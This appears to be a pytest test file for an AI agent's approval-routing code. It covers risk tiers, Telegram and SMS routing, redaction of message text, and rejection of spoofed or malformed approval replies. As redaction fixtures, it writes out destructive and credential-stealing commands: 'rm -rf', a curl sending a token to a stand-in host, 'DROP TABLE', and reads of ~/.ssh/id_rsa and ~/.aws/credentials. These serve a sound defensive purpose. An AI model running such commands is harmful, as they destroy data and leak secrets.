"""Approval routing: tiers, redaction, per-tier destinations and remote-reply validation.

Every chat id and phone number below is an obvious fake (``FAKE-...`` and the reserved 555-01xx range).
"""

from __future__ import annotations

import pytest

from agent import approval_routing as ar
from agent.guard_attestation import RemoteAskConfig

TG = "FAKE-TG-CHAT-0001"
SMS = "+15550100001"
SECRET = "sk-FAKE0123456789abcdefSECRETVALUE"
OWN = "own.address@example.invalid"
CFG = RemoteAskConfig(telegram_chat_ids=(TG,), sms_numbers=(SMS,), own_emails=(OWN,))


@pytest.fixture(autouse=True)
def _clean_registry():
    ar._pending.clear()
    yield
    ar._pending.clear()


class Recorder:
    def __init__(self, fail: tuple[str, ...] = ()):
        self.sent: list[tuple[str, str, str]] = []
        self.fail = fail

    def __call__(self, platform, chat_id, text):
        if platform in self.fail:
            raise RuntimeError("channel down")
        self.sent.append((platform, chat_id, text))
        return True


# ---- tiers ---------------------------------------------------------------------------------------------------------

HIGH_CASES = [
    ("plugin_rule:shared-guard:protected-delete:abc123def456", "Protected path delete"),
    ("shared-guard:browser-or-1password:abc123def456", "1Password MCP access always requires confirmation"),
    ("shared-guard:ward-boundary:abc123def456", "Ward merge"),
    ("shared-guard:mcp:railway:redeploy:abc123def456", "Railway redeploy"),
    ("shared-guard:guard-file:abc123def456", "Write to a guard file"),
    ("shared-guard:mcp:supabase:execute_sql:abc123def456", "SQL"),
    ("shared-guard:mcp:somenewserver:tool:abc123def456", "Something nobody has classified"),   # unknown -> high
    ("completely-unknown-tag", ""),                                                             # unknown -> high
    ("", ""),
    ("shared-guard:memory:supermemory:delete_document:abc123def456", "Delete a stored memory document"),  # routine key, delete reason
    ("shared-guard:mcp:paperclip:paperclipapirequest:abc", "Grant admin permission to a user"),             # access change
    ("shared-guard:cli-mail-calendar:abc", "Reads the API key from the vault"),                              # no recipients -> high
    ("shared-guard:mail:gmail:send:abc123def456", "Send an email to a colleague"),                            # no recipients parsed -> high
    ("shared-guard:mcp:somenewserver:restart:abc", "Restart the server and delete the data"),                 # restart wording does not hide delete
]
ROUTINE_CASES = [
    ("shared-guard:gateway-restart:abc123def456", "Restart the Hermes gateway"),
    ("shared-guard:gateway-restart:abc123def456", "Restart the gateway and release the old deploy; pushes follow"),
    ("shared-guard:gateway-restart:abc123def456", "Restart the gateway to apply a permission change and delete the stale lock"),
    ("shared-guard:mcp:somenewserver:x:abc", "Restart the Hermes server"),
    ("shared-guard:memory:supermemory:save:abc123def456", "Save a note to memory"),
    ("shared-guard:mcp:paperclip:paperclipapirequest:abc123def456", "POST to the task board"),
]


@pytest.mark.parametrize("rule_key, reason", HIGH_CASES)
def test_high_risk_tier(rule_key, reason):
    assert ar.classify(rule_key, reason)[0] == ar.TIER_HIGH


@pytest.mark.parametrize("rule_key, reason", ROUTINE_CASES)
def test_routine_tier(rule_key, reason):
    assert ar.classify(rule_key, reason)[0] == ar.TIER_ROUTINE


def test_default_tier_is_high():
    assert ar.DEFAULT_TIER == ar.TIER_HIGH
    assert ar.classify("never-seen-before", "plain words")[0] == ar.TIER_HIGH


def test_every_tier_rule_is_well_formed():
    for kind, pattern, tier, label in ar.TIER_RULES:
        assert kind in ("key", "text", "pin") and tier in (ar.TIER_HIGH, ar.TIER_ROUTINE) and label and pattern


# ---- routing -------------------------------------------------------------------------------------------------------

def test_routine_goes_to_telegram_only():
    assert ar.targets_for(ar.TIER_ROUTINE, CFG) == [("telegram", TG)]


def test_high_goes_to_telegram_and_sms():
    assert ar.targets_for(ar.TIER_HIGH, CFG) == [("telegram", TG), ("sms", SMS)]


def test_unknown_tier_value_is_treated_as_high():
    assert ar.targets_for("something-else", CFG) == [("telegram", TG), ("sms", SMS)]


def test_origin_chat_is_not_messaged_twice():
    assert ar.targets_for(ar.TIER_HIGH, CFG, origin_platform="telegram", origin_chat_id=TG) == [("sms", SMS)]
    assert ar.targets_for(ar.TIER_HIGH, CFG, origin_platform="sms", origin_chat_id=SMS) == [("telegram", TG)]


def test_no_config_sends_nothing():
    rec = Recorder()
    out = ar.announce("shared-guard:protected-delete:x", "delete", cfg=None, sender=rec) if False else ar.targets_for(ar.TIER_HIGH, None)
    assert out == [] and rec.sent == []


def test_announce_routes_by_tier():
    rec = Recorder()
    routine = ar.announce("shared-guard:gateway-restart:x", "Restart the gateway", request_id="a1" * 16, cfg=CFG, sender=rec)
    assert routine["tier"] == ar.TIER_ROUTINE and routine["sent"] == ["telegram"]
    assert [p for p, _, _ in rec.sent] == ["telegram"]
    rec.sent.clear()
    high = ar.announce("shared-guard:protected-delete:x", "Delete a protected path", request_id="b2" * 16, cfg=CFG, sender=rec)
    assert high["tier"] == ar.TIER_HIGH and sorted(high["sent"]) == ["sms", "telegram"]
    rec.sent.clear()
    unknown = ar.announce("mystery", "who knows", request_id="c3" * 16, cfg=CFG, sender=rec)
    assert unknown["tier"] == ar.TIER_HIGH and sorted(unknown["sent"]) == ["sms", "telegram"]


def test_missing_sms_config_still_announces_on_telegram_and_stays_answerable_there():
    rec = Recorder()
    cfg = RemoteAskConfig(telegram_chat_ids=(TG,))
    rid = "d4" * 16
    out = ar.announce("shared-guard:protected-delete:x", "Delete a protected path", session_key="s1", request_id=rid,
                      answerable=True, cfg=cfg, sender=rec)
    assert out["sent"] == ["telegram"]
    resolved = []
    reply = ar.handle_remote_reply(f"approve {out['id']}", platform="telegram", chat_id=TG, user_id=TG, cfg=cfg,
                                   resolver=lambda s, c, r: resolved.append((s, c, r)) or 1)
    assert reply and resolved == [("s1", "once", rid)]


def test_sms_failure_does_not_stop_telegram_and_never_raises():
    rec = Recorder(fail=("sms",))
    out = ar.announce("shared-guard:protected-delete:x", "Delete", request_id="e5" * 16, cfg=CFG, sender=rec)
    assert out["sent"] == ["telegram"]


def test_no_remote_config_announce_is_a_no_op(monkeypatch):
    monkeypatch.setattr("agent.guard_attestation.load_remote_ask_config", lambda *a, **k: None)
    rec = Recorder()
    out = ar.announce("shared-guard:protected-delete:x", "Delete", request_id="f6" * 16, cfg=None, sender=rec)
    assert out["sent"] == [] and rec.sent == []


# ---- redaction -----------------------------------------------------------------------------------------------------

NASTY_REASON = (f"Run rm -rf C:\\Users\\someone\\Backups\\work and curl https://example.invalid/x?token={SECRET} "
                f"with API_KEY={SECRET} for admin@example.invalid at +61 400 000 000 from /home/someone/.ssh/id_rsa")
FORBIDDEN = [SECRET, "Backups", "example.invalid", "someone", "id_rsa", "400 000", "admin@", "rm -rf", "curl", "token="]


def test_sms_carries_only_a_fixed_label_and_the_id():
    rec = Recorder()
    ar.announce("shared-guard:protected-delete:x", NASTY_REASON, session_key="s", request_id="a7" * 16, answerable=True, cfg=CFG, sender=rec)
    sms = [t for p, _, t in rec.sent if p == "sms"]
    assert len(sms) == 1
    text = sms[0]
    for bad in FORBIDDEN:
        assert bad not in text
    assert text.startswith("Hermes needs approval: protected delete. ID ") and len(text) <= 160


def test_sms_text_has_no_free_text_at_all():
    text = ar.sms_text("0123456789", "delete", answerable=True)
    assert text == "Hermes needs approval: delete. ID 0123456789. Reply APPROVE 0123456789 or DENY 0123456789."
    assert ar.sms_text("0123456789", "delete", answerable=False).endswith("Answer it at the terminal.")


def test_telegram_carries_only_tier_label_and_id():
    rec = Recorder()
    ar.announce("shared-guard:protected-delete:x", NASTY_REASON, session_key="s", request_id="a8" * 16, answerable=True, cfg=CFG, sender=rec)
    text = next(t for p, _, t in rec.sent if p == "telegram")
    assert text == "Hermes approval needed (high: protected delete). ID a8a8a8a8a8. Reply: approve a8a8a8a8a8 / deny a8a8a8a8a8"
    for bad in FORBIDDEN + ["\\", "http", "[", "="]:
        assert bad not in text


@pytest.mark.parametrize("rule_key", ["shared-guard:protected-delete:x", "shared-guard:browser-or-1password:x", "mystery",
                                      "shared-guard:gateway-restart:x", "shared-guard:mail:gmail:send:x"])
def test_no_channel_ever_carries_command_like_fragments(rule_key):
    rec = Recorder()
    reason = f"{NASTY_REASON} && git push --force origin main; DROP TABLE users; cat ~/.aws/credentials"
    ar.announce(rule_key, reason, session_key="s", request_id="ab" * 16, answerable=False, cfg=CFG, sender=rec)
    assert rec.sent
    for _, _, text in rec.sent:
        for bad in FORBIDDEN + ["git push", "DROP TABLE", "~/", ".aws", "&&", "main", "origin", "https", "C:\\", "/home"]:
            assert bad not in text, (rule_key, bad)


# ---- replies -------------------------------------------------------------------------------------------------------

def _announce(tier_key="shared-guard:protected-delete:x", *, reason="Delete a protected path", answerable=True, rid="9a" * 16, cfg=CFG, session="sess-1", **kw):
    return ar.announce(tier_key, reason, session_key=session, request_id=rid, answerable=answerable,
                       cfg=cfg, sender=Recorder(), **kw)


def _reply(text, *, platform="telegram", chat_id=TG, user_id=TG, chat_type="dm", cfg=CFG, calls=None, result=1, now=None):
    calls = [] if calls is None else calls
    out = ar.handle_remote_reply(text, platform=platform, chat_id=chat_id, user_id=user_id, chat_type=chat_type, cfg=cfg,
                                 resolver=lambda s, c, r: calls.append((s, c, r)) or result, now=now)
    return out, calls


def test_own_telegram_chat_can_approve_once_and_deny():
    a = _announce()
    out, calls = _reply(f"approve {a['id']}")
    assert out and calls == [("sess-1", "once", "9a" * 16)]
    a = _announce(rid="9b" * 16)
    out, calls = _reply(f"DENY {a['id']}")
    assert out and calls == [("sess-1", "deny", "9b" * 16)]


def test_own_sms_can_approve_a_high_risk_ask():
    a = _announce()
    out, calls = _reply(f"approve {a['id']}", platform="sms", chat_id=SMS, user_id=SMS)
    assert out and calls == [("sess-1", "once", "9a" * 16)]


def test_sms_cannot_answer_a_routine_ask_that_was_never_sent_to_sms():
    a = _announce("shared-guard:gateway-restart:x", reason="Restart the Hermes gateway")
    assert a["tier"] == ar.TIER_ROUTINE
    out, calls = _reply(f"approve {a['id']}", platform="sms", chat_id=SMS, user_id=SMS)
    assert out is None and calls == []


@pytest.mark.parametrize("what, kwargs", [
    ("another chat", dict(chat_id="FAKE-TG-CHAT-9999", user_id="FAKE-TG-CHAT-9999")),
    ("right chat, wrong sender", dict(user_id="FAKE-TG-USER-2")),
    ("group chat", dict(chat_type="group")),
    ("supergroup", dict(chat_type="supergroup")),
    ("another number", dict(platform="sms", chat_id="+15550100999", user_id="+15550100999")),
    ("sms id on telegram", dict(chat_id=SMS, user_id=SMS)),
    ("telegram id on sms", dict(platform="sms", chat_id=TG, user_id=TG)),
    ("other platform", dict(platform="discord")),
    ("empty sender", dict(chat_id="", user_id="")),
])
def test_spoofed_or_foreign_replies_are_ignored(what, kwargs):
    a = _announce()
    out, calls = _reply(f"approve {a['id']}", **kwargs)
    assert out is None and calls == [], what


@pytest.mark.parametrize("text", ["approve", "approve  ", "approve 12", "yes", "approve always", "approve all", "approve session",
                                  "always approve", "approve 9a9a9a9a9a9a9a9a9a", "/approve", "approve <id>"])
def test_only_the_exact_id_form_is_a_reply(text):
    _announce()
    out, calls = _reply(text)
    assert out is None and calls == []


def test_wrong_id_is_ignored_and_id_binds_the_request():
    a = _announce()
    other = "0" * 10 if a["id"] != "0" * 10 else "1" * 10
    out, calls = _reply(f"approve {other}")
    assert out is None and calls == []
    b = _announce(rid="7c" * 16, session="sess-2")
    out, calls = _reply(f"approve {b['id']}")
    assert calls == [("sess-2", "once", "7c" * 16)]  # resolved its own request, not the first one


def test_terminal_asks_are_not_answerable_remotely():
    a = _announce(answerable=False)
    out, calls = _reply(f"approve {a['id']}")
    assert out is None and calls == []


def test_expired_announcement_is_ignored():
    a = _announce(now=1000.0)
    out, calls = _reply(f"approve {a['id']}", now=1000.0 + ar._TTL_S + 1)
    assert out is None and calls == []


def test_missing_config_ignores_replies():
    a = _announce()
    out, calls = _reply(f"approve {a['id']}", cfg=None)
    # cfg=None makes handle_remote_reply load the user's config; none exists in the test home, so it is ignored.
    assert out is None and calls == []


def test_resolver_that_resolves_nothing_gives_no_confirmation():
    a = _announce()
    out, calls = _reply(f"approve {a['id']}", result=0)
    assert out is None


def test_reply_cannot_be_reused():
    a = _announce()
    assert _reply(f"approve {a['id']}")[0]
    assert _reply(f"approve {a['id']}")[0] is None


# ---- restarts and email ----------------------------------------------------------------------------------------------

@pytest.mark.parametrize("reason", ["Restart the Hermes gateway", "Restart the gateway, then push and deploy the release",
                                    "restart server", "Server restart for the new token settings"])
def test_gateway_restart_is_routine_even_with_high_risk_words(reason):
    tier, _ = ar.classify("shared-guard:gateway-restart:x", reason)
    assert tier == ar.TIER_ROUTINE
    rec = Recorder()
    out = ar.announce("shared-guard:gateway-restart:x", reason, request_id="c9" * 16, cfg=CFG, sender=rec)
    assert out["sent"] == ["telegram"]  # Telegram only, no SMS


MAIL_KEY = "plugin_rule:shared-guard:mail:gmail:send:abc123def456"


def _mail(args, own=(OWN,), key=MAIL_KEY):
    return ar.classify(key, "Send an email", tool_args=("mcp__gmail__send_email", args), own_emails=own)[0]


def test_email_to_own_addresses_only_is_routine():
    assert _mail({"to": OWN, "subject": "hi"}) == ar.TIER_ROUTINE
    assert _mail({"to": [OWN], "cc": OWN, "bcc": [OWN]}) == ar.TIER_ROUTINE
    assert _mail({"to": f"Me <{OWN}>"}) == ar.TIER_ROUTINE
    assert _mail({"tool_input": {"to": OWN}}) == ar.TIER_ROUTINE


def test_email_with_one_external_recipient_is_high():
    assert _mail({"to": [OWN, "someone.else@example.invalid"]}) == ar.TIER_HIGH
    assert _mail({"to": OWN, "cc": "someone.else@example.invalid"}) == ar.TIER_HIGH
    assert _mail({"to": OWN, "bcc": ["someone.else@example.invalid"]}) == ar.TIER_HIGH
    assert _mail({"tool_input": {"to": OWN, "cc": "someone.else@example.invalid"}}) == ar.TIER_HIGH
    assert _mail({"to": "someone.else@example.invalid"}) == ar.TIER_HIGH


def test_own_address_matches_case_insensitively_but_exactly():
    assert _mail({"to": "Own.Address@Example.INVALID"}) == ar.TIER_ROUTINE
    assert _mail({"to": "own.address@example.invalid.evil.example"}) == ar.TIER_HIGH
    assert _mail({"to": "x.own.address@example.invalid"}) == ar.TIER_HIGH
    assert _mail({"to": "own.address+tag@example.invalid"}) == ar.TIER_HIGH
    assert _mail({"to": "own.address@example.invalid"}, own=("Own.Address@Example.Invalid",)) == ar.TIER_ROUTINE


@pytest.mark.parametrize("args", [None, {}, {"subject": "no recipients"}, {"to": ""}, {"to": []}, {"cc": OWN},
                                  {"to": "not an address"}, {"to": [OWN, "garbage"]}, {"to": {"unexpected": "shape"}},
                                  {"to": 12345}, "to: someone"])
def test_missing_or_unparseable_recipients_are_high(args):
    assert _mail(args) == ar.TIER_HIGH


def test_missing_own_emails_config_makes_all_mail_high():
    assert _mail({"to": OWN}, own=()) == ar.TIER_HIGH
    assert _mail({"to": OWN}, own=None) == ar.TIER_HIGH
    cfg = RemoteAskConfig(telegram_chat_ids=(TG,), sms_numbers=(SMS,))  # no own_emails
    rec = Recorder()
    out = ar.announce(MAIL_KEY, "Send an email", request_id="d1" * 16, cfg=cfg, sender=rec, tool_args=("m", {"to": OWN}))
    assert out["tier"] == ar.TIER_HIGH and sorted(out["sent"]) == ["sms", "telegram"]


def test_mail_routing_end_to_end_uses_the_bound_call_arguments():
    token = ar.bind_ask_args("mcp__gmail__send_email", {"to": [OWN], "body": "secret body text"})
    try:
        rec = Recorder()
        own = ar.announce(MAIL_KEY, "Send an email", request_id="d2" * 16, cfg=CFG, sender=rec, tool_args=ar.current_ask_args())
    finally:
        ar.reset_ask_args(token)
    assert own["tier"] == ar.TIER_ROUTINE and own["sent"] == ["telegram"]
    assert all("secret body" not in t and OWN not in t for _, _, t in rec.sent)
    token = ar.bind_ask_args("mcp__gmail__send_email", {"to": [OWN, "someone.else@example.invalid"]})
    try:
        rec = Recorder()
        ext = ar.announce(MAIL_KEY, "Send an email", request_id="d3" * 16, cfg=CFG, sender=rec, tool_args=ar.current_ask_args())
    finally:
        ar.reset_ask_args(token)
    assert ext["tier"] == ar.TIER_HIGH and sorted(ext["sent"]) == ["sms", "telegram"]
    assert all("someone.else" not in t for _, _, t in rec.sent)
    assert ar.current_ask_args() is None


def test_no_bound_arguments_means_high():
    out = ar.announce(MAIL_KEY, "Send an email", request_id="d5" * 16, cfg=CFG, sender=Recorder(), tool_args=None)
    assert out["tier"] == ar.TIER_HIGH


def test_background_announcement_keeps_the_callers_context():
    """In a multiplex gateway the worker must see the owning profile's contextvars, not the launch profile's."""
    import contextvars
    import threading
    profile = contextvars.ContextVar("test_owning_profile", default="launch")
    seen, done = [], threading.Event()

    def sender(platform, dest, text):
        seen.append(profile.get())
        done.set()
        return True

    token = profile.set("secondary")
    try:
        ar.announce_in_background("shared-guard:gateway-restart:x", "Restart the gateway", request_id="b8" * 16,
                                  cfg=CFG, sender=sender)
    finally:
        profile.reset(token)
    assert done.wait(5) and seen == ["secondary"]
